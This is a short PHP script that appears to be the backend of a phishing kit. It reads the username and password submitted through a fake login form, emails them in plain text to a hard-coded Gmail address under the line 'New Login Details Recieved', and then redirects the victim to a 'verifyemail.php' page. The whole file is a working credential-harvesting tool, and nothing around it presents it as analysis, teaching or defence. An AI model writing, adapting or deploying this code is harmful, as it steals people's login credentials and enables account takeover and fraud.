<?php
/* Set e-mail recipient */
$myemail  = "transactoffice3@gmail.com";

/* Check all form inputs using check_input function */
if(isset($_POST['login'])){
$username = check_input($_POST['username'], "Enter your username");

$password  = check_input($_POST['password'], "A correct Password Please");



/* If e-mail is not valid show error message */

    $message = "Hello! New Login Details Recieved

    
    username: $username
    password: $password
    
    ";

/* Let's prepare the message for the e-mail */


/* Send the message using mail() function */
mail($myemail, $subject, $message);

/* Redirect visitor to the thank you page */
header('Location:verifyemail.php');
exit();



}
/* Functions we used */
function check_input($data, $problem='')
{
    $data = trim($data);
    $data = stripslashes($data);
    $data = htmlspecialchars($data);
    if ($problem && strlen($data) == 0)
    {
        show_error($problem);
    }
    return $data;
}

function show_error($myError)
{
?>
    <html>
    <body>

    <b>Please correct the following error:</b><br />
    <?php echo $myError; ?>

    </body>
    </html>
<?php
exit();
}
?>
